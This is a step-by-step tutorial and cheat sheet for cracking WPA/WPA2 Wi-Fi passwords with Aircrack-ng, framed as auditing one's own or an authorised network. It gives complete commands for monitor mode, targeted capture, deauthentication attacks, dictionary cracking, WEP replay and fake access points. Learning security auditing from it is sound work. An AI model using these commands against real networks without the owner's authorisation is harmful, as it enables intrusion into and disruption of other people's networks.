# Complete Wi-Fi Auditing Tutorial with Aircrack-ng

This tutorial will guide you through the process of auditing a WPA/WPA2 protected Wi-Fi network, from initial setup to capturing and cracking the handshake.

## Prerequisites
- A computer running **Kali Linux** (or any Linux distribution with Aircrack-ng installed).
- A **Wi-Fi adapter** that supports **monitor mode** and packet injection (e.g., Alfa AWUS036ACH, Panda PAU05). Internal laptop cards often do not support this.
- Basic command-line familiarity.

## Phase 1: Environment Setup

### Step 1: Check Your Wireless Interface
First, identify your wireless interface name.
```bash
iwconfig
sudo ifconfig
```
You will likely see an interface like `wlan0` or `wlp2s0`. Note that it is currently in "managed" mode .

### Step 2: Enable Monitor Mode
Monitor mode allows the card to listen to every packet in the air without connecting to a network.
```bash
# Kill processes that might interfere with monitor mode
sudo airmon-ng check kill

# Start monitor mode on your interface
sudo airmon-ng start wlan0
```
After running this, your interface will likely be renamed (e.g., `wlan0mon`). Verify this with `iwconfig` again .

## Phase 2: Network Reconnaissance

### Step 3: Scan for Target Networks
Use `airodump-ng` to discover all nearby access points (APs) and clients.
```bash
sudo airodump-ng wlan0mon
```
You will see a list of networks. Note the following details about your target (choose your own router for testing):
- **BSSID:** The MAC address of the target AP (format: `AA:BB:CC:DD:EE:FF`).
- **CH:** The channel the network is operating on (e.g., 1, 6, 11).
- **ESSID:** The network name (e.g., "MyHomeNetwork") .

Press `Ctrl+C` to stop the scan once you have identified your target.

## Phase 3: Capturing the WPA/WPA2 Handshake

### Step 4: Focused Capture on Target
Now, narrow your capture to the specific target network. Replace the placeholders with the information from Step 3.
```bash
sudo airodump-ng --bssid <Target_BSSID> -c <Channel_Number> -w capture wlan0mon
```
- `--bssid <MAC>`: Filters for your specific AP.
- `-c <channel>`: Locks the adapter to the correct channel.
- `-w capture`: Writes the captured packets to files named `capture-01.cap`, `capture-01.csv`, etc. .

Leave this terminal window open and running. You are now passively listening for a device to connect to the router.

### Step 5: Force a Handshake (Deauthentication Attack)
If no client is connecting naturally, you can force one to reconnect. **This is the most common method.** The handshake occurs when a device reconnects.

**Open a new terminal window** and run the following:
```bash
sudo aireplay-ng --deauth 4 -a <Target_BSSID> -c <Client_Station_MAC> wlan0mon
```
- `--deauth 4`: Sends 4 deauthentication packets. (Using `0` sends them continuously).
- `-a <Target_BSSID>`: The MAC address of the router.
- `-c <Client_MAC>`: The MAC address of a connected client (you can see these listed at the bottom of the `airodump-ng` window from Step 4) .

This sends packets to the client, tricking it into thinking it has been disconnected from the router. It will then automatically attempt to reconnect, generating the 4-way handshake.

### Step 6: Verify Handshake Capture
Look at your first terminal (where `airodump-ng` is running). At the top right corner, you should see a message: **`[WPA Handshake: <Target_BSSID>]`** .
Once you see this, you can stop both the `airodump-ng` and `aireplay-ng` processes with `Ctrl+C`. The handshake is now saved in the `capture-01.cap` file .

## Phase 4: Cracking the Password

### Step 7: Crack with a Dictionary Attack
Now, use `aircrack-ng` to attempt to find the password in a wordlist. Kali Linux includes the famous `rockyou.txt` wordlist.
```bash
# Decompress the wordlist if you haven't already
sudo gunzip /usr/share/wordlists/rockyou.txt.gz

# Run aircrack-ng
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap
```
- `-w <wordlist>`: Specifies the path to your dictionary file.
- `capture-01.cap`: The file containing the handshake .

If the network password is contained in your wordlist, `aircrack-ng` will display it on the screen.

### Step 8: Clean Up
After your audit, return your network card to normal operation and restart the network services.
```bash
# Stop monitor mode
sudo airmon-ng stop wlan0mon

# Restart network manager
sudo systemctl restart NetworkManager
```
Your Wi-Fi should now work normally again .

---

# Part 2: Aircrack-ng Cheat Sheet

For quick reference during an authorized assessment, use this cheat sheet.

## Interface Management (airmon-ng)
| Command | Description |
| :--- | :--- |
| `sudo airmon-ng` | Check the status of wireless interfaces. |
| `sudo airmon-ng check kill` | Kill processes that could interfere with monitor mode. |
| `sudo airmon-ng start wlan0` | Start monitor mode on `wlan0` (interface renames to `wlan0mon`). |
| `sudo airmon-ng stop wlan0mon` | Stop monitor mode and revert interface to managed mode. |
| `sudo iwconfig` | Check current mode of wireless interfaces. |

## Packet Capture & Reconnaissance (airodump-ng)
| Command | Description |
| :--- | :--- |
| `sudo airodump-ng wlan0mon` | Scan and display all nearby access points and clients. |
| `sudo airodump-ng -c <ch> --bssid <MAC> -w <file> wlan0mon` | Capture traffic on a specific channel and BSSID, saving to a file. |
| `sudo airodump-ng -c <ch> --bssid <MAC> -w <file> --ivs wlan0mon` | Capture only IVs (Initialization Vectors) - useful for WEP attacks. |

## Packet Injection & Attacks (aireplay-ng)
| Command | Description |
| :--- | :--- |
| `sudo aireplay-ng --test wlan0mon` | Injection test: checks if your card can inject packets properly. |
| `sudo aireplay-ng --deauth <#> -a <AP_MAC> -c <Client_MAC> wlan0mon` | Send deauthentication packets to force a client to reconnect. Use `0` for continuous. |
| `sudo aireplay-ng --fakeauth <delay> -e <ESSID> -a <AP_MAC> -h <Your_MAC> wlan0mon` | Fake authentication with an AP (required for some WEP attacks). |
| `sudo aireplay-ng --arpreplay -b <AP_MAC> -h <Client_MAC> wlan0mon` | ARP request replay attack (for WEP). |

## Cracking (aircrack-ng)
| Command | Description |
| :--- | :--- |
| `aircrack-ng -w <wordlist.txt> <capture.cap>` | Standard WPA/WPA2 dictionary attack against a handshake in a .cap file. |
| `aircrack-ng -b <AP_MAC> -w <wordlist.txt> <capture.cap>` | Crack targeting a specific BSSID in the capture file. |
| `aircrack-ng -a 1 -e <ESSID> -l <key.txt> <capture.ivs>` | Crack WEP key and write the found key to `key.txt` . |
| `aircrack-ng -j <output.hccapx> <capture.cap>` | Convert a .cap file to .hccapx format for cracking with Hashcat . |
| `aircrack-ng -J <output.hccap> <capture.cap>` | Convert a .cap file to .hccap (old format) . |

## Fake Access Point (airbase-ng)
| Command | Description |
| :--- | :--- |
| `sudo airbase-ng -e "<SSID>" -c <channel> wlan0mon` | Create a fake access point with a specific SSID . |
| `sudo airbase-ng -e "<SSID>" -c <channel> -W 1 -L wlan0mon` | Create a fake AP and attempt to capture WPA handshakes from clients. |

## Common Workflow Example
```bash
# 1. Start monitor mode
sudo airmon-ng start wlan0

# 2. Find target and note BSSID & Channel
sudo airodump-ng wlan0mon

# 3. Start focused capture on target
sudo airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w handshake wlan0mon

# 4. In new terminal, deauth a client to force handshake
sudo aireplay-ng --deauth 4 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0mon

# 5. Verify handshake is shown in first terminal, then stop captures.

# 6. Crack the password
aircrack-ng -w /usr/share/wordlists/rockyou.txt handshake-01.cap
```

### Key for Placeholders:
- `<wlan0>`: Your wireless interface name.
- `<wlan0mon>`: Your interface in monitor mode.
- `<MAC>` / `<AP_MAC>`: The target router's MAC address (BSSID).
- `<Client_MAC>`: The MAC address of a connected client.
- `<#>`: Number of packets (e.g., 4 for deauth).
- `<file>`: Base filename for captured data.